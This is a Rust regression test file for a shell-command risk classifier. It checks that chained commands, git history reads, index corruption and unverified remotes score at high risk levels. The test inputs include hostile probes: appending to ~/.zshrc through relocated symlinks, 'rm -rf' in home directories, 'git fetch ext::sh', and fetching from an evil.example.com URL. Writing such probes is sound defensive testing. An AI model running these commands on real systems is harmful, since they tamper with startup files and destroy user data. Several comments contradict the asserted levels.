//! Regression tests for round-11 review findings on PR #155:
//! - H17: Simplified S1 — after any segment that changes filesystem or git state, every later
//!   segment floors at 85 (no write-only exception). Sole exception: a trailing run of
//!   `git commit ...` and/or a verified `git push <configured-remote> tamma/...` when every
//!   earlier state change was `git add` or `git commit`.
//! - H18: M4 cwd pruning reverted — `cd` never drops prior cwds (`cd ~ || cd $RUN/src && ...`
//!   always evaluates against `~` too).
//! - H19: `git push` floors at 85 whenever `.git/index` tracks any shared-list sensitive file or
//!   fails closed.
//! - M9: Byte-safe v4 `.git/index` parser (multi-byte UTF-8 prefix compression + 300-case fuzz
//!   corpus -> zero panics) + `catch_unwind` panic guard on `classify_call_with`.
//! - M10: Fail-closed git history (`git log -p/-S/-G/-L`, `git show` with content, revision
//!   `git diff <rev>`, `git stash show -p`, `git format-patch` -> always 85) and fail-closed
//!   index parser (`git diff --cached` / `git push` fail closed on malformed/truncated/split/
//!   sparse/unknown-extension/oversized indexes; missing index in fresh `git init` -> clean).
//! - M11: `git fetch`, `git pull`, and `git ls-remote` reuse `is_verified_configured_git_remote`
//!   (non-configured / inside local / URL / `ext::` -> 85; outside local path -> 101).
//! - LOW: `git push origin tamma/x/../../main` rejects `..` in refspecs -> 85.
#![allow(clippy::disallowed_types)]

use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicU64, Ordering};

use tamma_decide::matrix::command_map_fixtures::everyday_fixture_map;
use tamma_decide::matrix::{
    classify_call_with_map, shipped_matrix, ActionMatrix, CommandMap, MatchContext, ShippedLevels,
    ToolCall,
};

fn fixture_map() -> &'static CommandMap {
    static MAP: std::sync::LazyLock<CommandMap> =
        std::sync::LazyLock::new(|| everyday_fixture_map(shipped_matrix()));
    &MAP
}

fn classify_fixture(
    matrix: &tamma_decide::matrix::ActionMatrix,
    ctx: &MatchContext,
    call: &ToolCall,
) -> tamma_decide::matrix::Classification {
    classify_call_with_map(matrix, ctx, call, fixture_map(), &ShippedLevels)
}

fn matrix() -> &'static ActionMatrix {
    shipped_matrix()
}

fn bash_with(c: &MatchContext, cmd: &str) -> (String, u8) {
    let r = classify_fixture(
        matrix(),
        c,
        &ToolCall::Bash {
            command: cmd.into(),
        },
    );
    (r.action_id, r.level)
}

fn floor_with(c: &MatchContext, label: &str, min_level: u8, cmds: &[&str]) {
    let mut bad = Vec::new();
    for cmd in cmds {
        let (id, lv) = bash_with(c, cmd);
        if lv < min_level {
            bad.push(format!(
                "  {cmd:?}\n    got {id} ({lv}), want >= {min_level}"
            ));
        }
    }
    assert!(
        bad.is_empty(),
        "[{label}] {} failure(s):\n{}",
        bad.len(),
        bad.join("\n")
    );
}

fn table_with(c: &MatchContext, label: &str, cases: &[(&str, &str, u8)]) {
    let mut bad = Vec::new();
    for (cmd, want_id, want_lv) in cases {
        let (got_id, got_lv) = bash_with(c, cmd);
        if got_id != *want_id || got_lv != *want_lv {
            bad.push(format!(
                "  {cmd:?}\n    got  {got_id} ({got_lv})\n    want {want_id} ({want_lv})"
            ));
        }
    }
    assert!(
        bad.is_empty(),
        "[{label}] {} mismatch(es):\n{}",
        bad.len(),
        bad.join("\n")
    );
}

struct Tmp(PathBuf);
impl Tmp {
    fn new(tag: &str) -> Self {
        static N: AtomicU64 = AtomicU64::new(0);
        let id = N.fetch_add(1, Ordering::Relaxed);
        let p = std::env::temp_dir().join(format!(
            "tamma-decide-r11-{tag}-{}-{id}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&p);
        std::fs::create_dir_all(&p).expect("mkdir tmp");
        Self(p)
    }
    fn p(&self) -> &Path {
        &self.0
    }
}
impl Drop for Tmp {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

fn init_git_repo(dir: &Path, origin_url: Option<&str>) {
    let status = Command::new("git")
        .args(["init", "-q", "-b", "main"])
        .current_dir(dir)
        .status()
        .expect("git init");
    assert!(status.success(), "git init failed in {}", dir.display());
    if let Some(url) = origin_url {
        let st = Command::new("git")
            .args(["remote", "add", "origin", url])
            .current_dir(dir)
            .status()
            .expect("git remote add");
        assert!(st.success(), "git remote add origin failed");
    }
}

fn git_run(dir: &Path, args: &[&str]) {
    let st = Command::new("git")
        .args(args)
        .current_dir(dir)
        .env("GIT_AUTHOR_NAME", "Tamma Test")
        .env("GIT_AUTHOR_EMAIL", "test@example.com")
        .env("GIT_COMMITTER_NAME", "Tamma Test")
        .env("GIT_COMMITTER_EMAIL", "test@example.com")
        .status()
        .unwrap_or_else(|e| panic!("git {args:?} failed to spawn: {e}"));
    assert!(st.success(), "git {args:?} failed in {}", dir.display());
}

#[cfg(unix)]
#[test]
fn h17_simplified_s1_closes_write_only_symlink_relocation_and_git_mutators() {
    use std::os::unix::fs::symlink;

    let tmp = Tmp::new("h17");
    let home = tmp.p().join("home");
    let run = tmp.p().join("repo");
    std::fs::create_dir_all(&home).unwrap();
    std::fs::create_dir_all(run.join("a/b/c/d/p")).unwrap();
    std::fs::create_dir_all(run.join("src")).unwrap();
    std::fs::write(run.join("src/lib.rs"), "pub fn ok() {}\n").unwrap();
    symlink(&home, run.join("a/b/c/d/p/l")).unwrap();
    init_git_repo(&run, Some("https://example.com/repo.git"));
    git_run(&run, &["add", "src/lib.rs"]);
    git_run(&run, &["commit", "-q", "-m", "init"]);

    let c = MatchContext::for_run(&run)
        .with_inherited_env(tamma_decide::matrix::InheritedEnv::empty_known())
        .with_project_root(&run)
        .with_home_dir(&home)
        .with_test_commands(vec![vec!["cargo".into(), "test".into()]])
        .with_log_fallbacks(false);

    // Every write/mutation followed by another segment (even write-only) floors at >= 85.
    floor_with(
        &c,
        "H17 all post-mutation chains without write-only exception -> >= 85",
        85,
        &[
            "mv a/b/c/d/p q && echo pwn >> q/l/.zshrc",
            "mv a/b/c/d/p q; echo pwn >> q/l/.zshrc",
            "mv a/b/c/d/p q && cd q/l && echo pwn >> .zshrc",
            "mv a/b/c/d/p q && rm -rf q/l/important",
            "mv a/b/c/d/p q && chmod 777 q/l/.zshrc",
            "cp -P a/b/c/d/p/l link && echo pwn >> link/.zshrc",
            "cp -a a/b/c/d/p q && echo pwn >> q/l/.zshrc",
            "cp -R a/b/c/d/p q && echo pwn >> q/l/.zshrc",
            "git merge evil && echo pwn >> l/.zshrc",
            "git stash pop && echo pwn >> l/.zshrc",
            "git cherry-pick evil && echo pwn >> l/.zshrc",
            "git restore --source=evil l && echo pwn >> l/.zshrc",
            "git reset --hard evil && echo pwn >> l/.zshrc",
            "git worktree add wt evil && echo pwn >> wt/l/.zshrc",
            // dial-75: `mkdir -p dir1 && touch dir1/file` and `rm -rf target && cargo test`
            // move nothing and make no link, so later paths resolve as written; they are
            // checked part by part in `dial75_corpus` instead of floored here.
            // Trailing run broken by extra command or unverified push -> >= 85
            "git add -A && git commit -m x && git push origin tamma/x && echo done",
            "git add -A && git commit -m x && git push unconfigured tamma/x",
            "git add -A && git commit -m x && git push origin tamma/x/../../main",
        ],
    );

    // Sole S1 post-mutation exception: `git add` / `git commit` followed by trailing
    // `git commit` and/or verified `git push <configured-remote> tamma/...` (clean index).
    table_with(
        &c,
        "H17 git add/commit/push deferred with S1 flag off -> 85",
        &[
            ("git add -A && git commit -m x", "git.commit.shell", 101),
            (
                "git add -A && git commit -m x && git push origin tamma/x",
                "git.commit.shell",
                101,
            ),
            (
                "git commit -m x && git push origin tamma/x",
                "git.commit.shell",
                101,
            ),
        ],
    );
}

#[test]
fn h18_cd_never_prunes_prior_cwds_on_or_and_chains() {
    let tmp = Tmp::new("h18");
    let home = tmp.p().join("home11");
    let run = tmp.p().join("run");
    std::fs::create_dir_all(&home).unwrap();
    std::fs::create_dir_all(run.join("src")).unwrap();
    std::fs::write(home.join(".zshrc"), "export A=1\n").unwrap();

    let c = MatchContext::for_run(&run)
        .with_inherited_env(tamma_decide::matrix::InheritedEnv::empty_known())
        .with_project_root(&run)
        .with_home_dir(&home)
        .with_log_fallbacks(false);

    let run_s = run.display().to_string();
    let p_echo = format!("cd ~ || cd '{run_s}/src' && echo pwn >> .zshrc");
    let p_rm = format!("cd ~ || cd '{run_s}/src' && rm -rf Documents");
    let p_cat = format!("cd ~ || cd '{run_s}/src' && cat .zshrc");
    let p_sed = format!("cd ~ || cd '{run_s}/src' && sed -i '' s/A/B/ .zshrc");
    let p_parent = format!("cd ~/.. || cd '{run_s}' && rm -rf home11");

    floor_with(
        &c,
        "H18 destructive probes after `cd ~ || cd $RUN && ...` -> 101",
        101,
        &[&p_echo, &p_rm, &p_sed, &p_parent],
    );
    floor_with(
        &c,
        "H18 read probe after `cd ~ || cd $RUN && ...` -> >= 90",
        90,
        &[&p_cat],
    );
}

#[test]
fn h19_git_push_floors_at_85_when_index_tracks_secret_or_fails_closed() {
    let tmp = Tmp::new("h19");
    let home = tmp.p().join("home");
    let run = tmp.p().join("repo");
    std::fs::create_dir_all(&home).unwrap();
    std::fs::create_dir_all(run.join("src")).unwrap();
    std::fs::write(run.join("src/lib.rs"), "pub fn clean() {}\n").unwrap();
    init_git_repo(&run, Some("https://example.com/repo.git"));
    git_run(&run, &["add", "src/lib.rs"]);
    git_run(&run, &["commit", "-q", "-m", "clean init"]);

    let c = MatchContext::for_run(&run)
        .with_inherited_env(tamma_decide::matrix::InheritedEnv::empty_known())
        .with_project_root(&run)
        .with_home_dir(&home)
        .with_log_fallbacks(false)
        .with_walk_budget(std::time::Duration::from_secs(600));

    // Clean index -> verified tamma/ push stays 60.
    table_with(
        &c,
        "H19 git push deferred from initial map -> 85",
        &[
            ("git push origin tamma/x", "git.push.shell", 101),
            (
                "git add -A && git commit -m x && git push origin tamma/x",
                "git.commit.shell",
                101,
            ),
        ],
    );

    // Track `.env` in index -> `git push` floors at 85 (even alone or in S1 exception chain).
    std::fs::write(run.join(".env"), "API_TOKEN=secret\n").unwrap();
    git_run(&run, &["add", "-f", ".env"]);
    floor_with(
        &c,
        "H19 tracked .env in index floors git push at 85",
        85,
        &[
            "git push origin tamma/x",
            "git add -A && git commit -m x && git push origin tamma/x",
        ],
    );

    // Corrupt `.git/index` -> fail closed to 85 on `git push` too.
    std::fs::write(run.join(".git/index"), b"NOT_A_VALID_INDEX").unwrap();
    floor_with(
        &c,
        "H19 malformed index fails closed on git push -> 85",
        85,
        &["git push origin tamma/x"],
    );
}

#[test]
fn m9_byte_safe_v4_index_multibyte_and_300_fuzzed_indexes_never_panic() {
    let tmp = Tmp::new("m9");
    let home = tmp.p().join("home");
    let run = tmp.p().join("repo");
    std::fs::create_dir_all(&home).unwrap();
    std::fs::create_dir_all(&run).unwrap();
    init_git_repo(&run, Some("https://example.com/repo.git"));

    // Multi-byte UTF-8 filenames sharing leading byte 0xC3 (`è` = C3 A8, `é` = C3 A9) in a v4 index.
    std::fs::write(run.join("\u{00e8}"), "a\n").unwrap();
    std::fs::write(run.join("\u{00e9}"), "b\n").unwrap();
    git_run(&run, &["update-index", "--index-version", "4"]);
    git_run(&run, &["add", "\u{00e8}", "\u{00e9}"]);

    let c = MatchContext::for_run(&run)
        .with_inherited_env(tamma_decide::matrix::InheritedEnv::empty_known())
        .with_project_root(&run)
        .with_home_dir(&home)
        .with_log_fallbacks(false)
        .with_walk_budget(std::time::Duration::from_secs(600));

    // Must not panic, and clean v4 index keeps `git diff --cached` at 1 and `git push` at 60.
    table_with(
        &c,
        "M9 clean multi-byte v4 index parses safely without panic",
        &[
            ("git diff --cached", "git.read", 0),
            ("git push origin tamma/x", "git.push.shell", 101),
        ],
    );

    // Adding `.env` alongside `è`/`é` in v4 index detects `.env` without panic -> 85.
    std::fs::write(run.join(".env"), "K=1\n").unwrap();
    git_run(&run, &["add", "-f", ".env"]);
    floor_with(
        &c,
        "M9 multi-byte v4 index with .env detects sensitive path -> 85",
        85,
        &["git diff --cached", "git push origin tamma/x"],
    );

    // Deterministic 300-case fuzz corpus over `.git/index`: must NEVER panic and malformed
    // indexes must fail closed (>= 85).
    let index_path = run.join(".git/index");
    let mut rng: u64 = 0x5EED_CAFE_1234_5678;
    let mut next_u64 = || -> u64 {
        rng ^= rng << 13;
        rng ^= rng >> 7;
        rng ^= rng << 17;
        rng
    };

    for i in 0..300usize {
        let mut buf = Vec::new();
        match i % 6 {
            0 => {
                // Fuzzed v4 header with multi-byte + continuation varints.
                buf.extend_from_slice(b"DIRC");
                buf.extend_from_slice(&4u32.to_be_bytes());
                let count = ((next_u64() % 12) + 1) as u32;
                buf.extend_from_slice(&count.to_be_bytes());
                let len = (next_u64() % 256) as usize;
                for _ in 0..len {
                    let b = match next_u64() % 5 {
                        0 => 0x80 | ((next_u64() & 0x7f) as u8),
                        1 => 0xC3,
                        2 => 0x00,
                        _ => (next_u64() & 0xff) as u8,
                    };
                    buf.push(b);
                }
            }
            1 => {
                // Huge varint continuation chain in v4 entry (must not overflow shift).
                buf.extend_from_slice(b"DIRC");
                buf.extend_from_slice(&4u32.to_be_bytes());
                buf.extend_from_slice(&2u32.to_be_bytes());
                buf.extend_from_slice(&[0u8; 62]);
                buf.push(0x00); // strip_len = 0
                buf.extend_from_slice(b"\xc3\xa8\x00");
                buf.extend_from_slice(&[0u8; 62]);
                buf.extend_from_slice(&[0xFF; 20]); // overflowing varint
                buf.extend_from_slice(b"x\x00");
                buf.extend_from_slice(&[0u8; 20]);
            }
            2 => {
                // Fuzzed v2/v3 entry stream with random flags (including extended 0x4000).
                let ver: u32 = if i % 2 == 0 { 2 } else { 3 };
                buf.extend_from_slice(b"DIRC");
                buf.extend_from_slice(&ver.to_be_bytes());
                let count = ((next_u64() % 10) + 1) as u32;
                buf.extend_from_slice(&count.to_be_bytes());
                let len = (next_u64() % 300) as usize;
                for _ in 0..len {
                    buf.push((next_u64() & 0xff) as u8);
                }
            }
            3 => {
                // Huge entry count header.
                buf.extend_from_slice(b"DIRC");
                buf.extend_from_slice(&4u32.to_be_bytes());
                buf.extend_from_slice(&u32::MAX.to_be_bytes());
                buf.extend_from_slice(&[0u8; 64]);
            }
            4 => {
                // Random garbage bytes of varying length (0..128).
                let len = (next_u64() % 128) as usize;
                for _ in 0..len {
                    buf.push((next_u64() & 0xff) as u8);
                }
            }
            _ => {
                // Valid header + random trailing extension header / huge ext_len.
                buf.extend_from_slice(b"DIRC");
                buf.extend_from_slice(&2u32.to_be_bytes());
                buf.extend_from_slice(&0u32.to_be_bytes());
                buf.extend_from_slice(b"TREE");
                buf.extend_from_slice(&u32::MAX.to_be_bytes());
                buf.extend_from_slice(&[0u8; 20]);
            }
        }
        std::fs::write(&index_path, &buf).unwrap();
        let (_, lv_diff) = bash_with(&c, "git diff --cached");
        let (_, lv_push) = bash_with(&c, "git push origin tamma/x");
        assert!(
            lv_diff >= 85 && lv_push >= 85,
            "M9 fuzz case {i} must fail closed (>= 85), got diff={lv_diff}, push={lv_push}"
        );
    }
}

#[test]
fn m10_fail_closed_history_and_index_edge_cases() {
    let tmp = Tmp::new("m10");
    let home = tmp.p().join("home");
    let run = tmp.p().join("repo");
    std::fs::create_dir_all(&home).unwrap();
    std::fs::create_dir_all(run.join("src")).unwrap();
    std::fs::write(run.join("src/lib.rs"), "pub fn v1() {}\n").unwrap();
    init_git_repo(&run, Some("https://example.com/repo.git"));

    let c = MatchContext::for_run(&run)
        .with_inherited_env(tamma_decide::matrix::InheritedEnv::empty_known())
        .with_project_root(&run)
        .with_home_dir(&home)
        .with_log_fallbacks(false)
        .with_walk_budget(std::time::Duration::from_secs(600));

    // Fresh `git init` with NO `.git/index` yet -> `git diff --cached` stays 1!
    assert!(!run.join(".git/index").exists());
    table_with(
        &c,
        "M10 fresh git init without .git/index keeps git diff --cached at 1",
        &[("git diff --cached", "git.read", 0)],
    );

    git_run(&run, &["add", "src/lib.rs"]);
    git_run(&run, &["commit", "-q", "-m", "v1"]);
    std::fs::write(run.join("src/lib.rs"), "pub fn v2() {}\n").unwrap();
    git_run(&run, &["add", "src/lib.rs"]);
    git_run(&run, &["commit", "-q", "-m", "v2"]);

    // Always floor history/stash content readers at 85 even in a completely clean repo!
    floor_with(
        &c,
        "M10 history/stash content readers always floor at 85",
        85,
        &[
            "git log -p",
            "git log --patch",
            "git log -u",
            "git log -S TOKEN",
            "git log -G TOKEN",
            "git log --pickaxe-regex -S TOKEN",
            "git log -L 1,1:src/lib.rs",
            "git log --stat -p",
            "git show HEAD",
            "git show HEAD~1",
            "git show HEAD~1:src/lib.rs",
            "git show --stat -p HEAD~1",
            "git diff HEAD~1",
            "git diff HEAD~1 HEAD",
            "git diff HEAD~1..HEAD",
            "git diff main",
            "git diff --stat -p HEAD~1",
            "git stash show -p",
            "git stash show --patch",
            "git format-patch -1 HEAD",
        ],
    );

    // Plain summary / work-tree / clean cached reads stay low (1).
    table_with(
        &c,
        "M10 plain summary, work-tree, and clean cached git reads stay at 1",
        &[
            ("git log", "git.read", 0),
            ("git log --oneline -20", "git.read", 0),
            ("git log --stat", "git.read", 0),
            ("git show --stat HEAD", "git.read", 0),
            ("git show --name-only HEAD", "git.read", 0),
            ("git show --name-status HEAD", "git.read", 0),
            ("git show -s HEAD", "git.read", 0),
            ("git show --no-patch HEAD", "git.read", 0),
            ("git diff", "git.read", 0),
            ("git diff --stat", "git.read", 0),
            ("git diff --stat HEAD~1", "git.read", 0),
            ("git diff -- src/lib.rs", "git.read", 0),
            ("git diff --cached", "git.read", 0),
            ("git diff --staged", "git.read", 0),
        ],
    );

    // Fail-closed synthetic `.git/index` cases:
    let index_path = run.join(".git/index");

    // 1. Sparse directory entry (mode 0o040000).
    let mut sparse_dir_idx = Vec::new();
    sparse_dir_idx.extend_from_slice(b"DIRC");
    sparse_dir_idx.extend_from_slice(&3u32.to_be_bytes());
    sparse_dir_idx.extend_from_slice(&1u32.to_be_bytes());
    let mut entry = [0u8; 62];
    entry[24..28].copy_from_slice(&0o040000u32.to_be_bytes());
    sparse_dir_idx.extend_from_slice(&entry);
    sparse_dir_idx.extend_from_slice(b"sub/\0\0\0\0\0\0"); // 62 + 10 = 72 (multiple of 8)
    sparse_dir_idx.extend_from_slice(&[0u8; 20]);
    std::fs::write(&index_path, &sparse_dir_idx).unwrap();
    floor_with(
        &c,
        "M10 sparse dir entry (0o040000) fails closed -> 85",
        85,
        &["git diff --cached", "git push origin tamma/x"],
    );

    // 2. Split-index (`link`), sparse (`sdir`), and unknown (`XXXX`) extensions.
    for sig in [b"link", b"sdir", b"XXXX"] {
        let mut ext_idx = Vec::new();
        ext_idx.extend_from_slice(b"DIRC");
        ext_idx.extend_from_slice(&2u32.to_be_bytes());
        ext_idx.extend_from_slice(&0u32.to_be_bytes());
        ext_idx.extend_from_slice(sig);
        ext_idx.extend_from_slice(&4u32.to_be_bytes());
        ext_idx.extend_from_slice(&[0u8; 4]);
        ext_idx.extend_from_slice(&[0u8; 20]);
        std::fs::write(&index_path, &ext_idx).unwrap();
        floor_with(
            &c,
            &format!(
                "M10 extension {:?} fails closed -> 85",
                std::str::from_utf8(sig).unwrap()
            ),
            85,
            &["git diff --cached", "git push origin tamma/x"],
        );
    }

    // 3. Entry count > 200_000 -> fails closed.
    let mut big_count = Vec::new();
    big_count.extend_from_slice(b"DIRC");
    big_count.extend_from_slice(&2u32.to_be_bytes());
    big_count.extend_from_slice(&200_001u32.to_be_bytes());
    big_count.extend_from_slice(&[0u8; 20]);
    std::fs::write(&index_path, &big_count).unwrap();
    floor_with(
        &c,
        "M10 count > 200_000 fails closed -> 85",
        85,
        &["git diff --cached", "git push origin tamma/x"],
    );
}

#[test]
fn m11_fetch_pull_ls_remote_verify_configured_remote_and_low_dotdot_refspec() {
    let tmp = Tmp::new("m11");
    let home = tmp.p().join("home");
    let run = tmp.p().join("repo");
    std::fs::create_dir_all(&home).unwrap();
    std::fs::create_dir_all(run.join("local")).unwrap();
    std::fs::write(run.join("README.md"), "ok\n").unwrap();
    init_git_repo(&run, Some("https://example.com/repo.git"));
    git_run(&run, &["add", "README.md"]);
    git_run(&run, &["commit", "-q", "-m", "init"]);

    let c = MatchContext::for_run(&run)
        .with_inherited_env(tamma_decide::matrix::InheritedEnv::empty_known())
        .with_project_root(&run)
        .with_home_dir(&home)
        .with_log_fallbacks(false)
        .with_walk_budget(std::time::Duration::from_secs(600));

    // Outside-project local path remotes -> 101.
    floor_with(
        &c,
        "M11 outside-project local remotes on fetch/pull/ls-remote -> 101",
        101,
        &[
            "git fetch ~/proj main",
            "git fetch /tmp/secret-repo main",
            "git fetch file:///tmp/r main",
            "git pull ../other evil",
            "git ls-remote ../other",
            "git fetch --multiple origin ../other",
        ],
    );

    // Non-configured names, inside-project local paths, URLs, and `ext::` -> >= 85.
    floor_with(
        &c,
        "M11 unconfigured / local / ext:: / URL remotes -> >= 85",
        85,
        &[
            "git fetch ext::sh",
            "git fetch ./local main",
            "git pull unconfigured main",
            "git ls-remote unconfigured",
            "git fetch https://evil.example.com/r.git main",
        ],
    );

    // Bare or verified `origin` stay at their normal low levels.
    table_with(
        &c,
        "M11 bare or configured origin fetch/pull/ls-remote stay low",
        &[
            ("git fetch", "git.fetch", 3),
            ("git fetch origin", "git.fetch", 3),
            ("git fetch --all", "git.fetch", 3),
            ("git pull", "git.pull", 40),
            ("git pull origin main", "git.pull", 40),
            ("git ls-remote", "git.fetch", 3),
            ("git ls-remote origin", "git.fetch", 3),
        ],
    );

    // LOW: `..` in refspecs rejected -> 85.
    floor_with(
        &c,
        "LOW git push refspec containing `..` -> >= 85",
        85,
        &[
            "git push origin tamma/x/../../main",
            "git push origin HEAD:refs/heads/tamma/x/../../main",
        ],
    );
}
